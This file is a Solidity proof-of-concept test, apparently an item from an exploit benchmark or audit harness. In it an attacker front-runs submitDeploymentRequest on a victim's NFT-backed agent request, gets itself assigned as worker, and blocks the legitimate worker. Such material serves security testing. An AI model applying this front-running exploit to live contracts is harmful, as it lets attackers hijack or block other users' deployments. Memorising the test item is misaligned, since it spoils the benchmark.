// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_149_L06_r1 is ExhibitHarness {
    MockERC721 nft;
    address victim = address(0xBEEF);
    address attacker = address(0xBAD);
    address worker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);

    function _setupNFT() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, 1);
        nft.mint(victim, 2);
    }

    function _createReq(bytes32 pid, uint256 tokenId) private returns (bytes32 reqId) {
        vm.prank(victim);
        reqId = blueprint.createAgentWithNFT(pid, "proposal", address(0), "server", tokenId);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _attacker(attacker);
        _setupNFT();

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));
        bytes32 req1 = _createReq(pid1, 1);
        bytes32 req2 = _createReq(pid2, 2);

        bytes memory data1 = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1);
        vm.startPrank(worker);
        bool okBefore = _probe("workerPickup", address(blueprint), data1);
        vm.stopPrank();
        assertTrue(okBefore, "worker pickup before attack failed");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, req2);
        (, address assigned) = blueprint.requestDeploymentStatus(req2);
        assertEq(assigned, attacker, "attacker not assigned as worker");

        bytes memory data2 = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2);
        vm.startPrank(worker);
        bool okAfter = _probe("workerPickup", address(blueprint), data2);
        vm.stopPrank();
        assertFalse(okAfter, "worker pickup after attack should revert");
    }
}
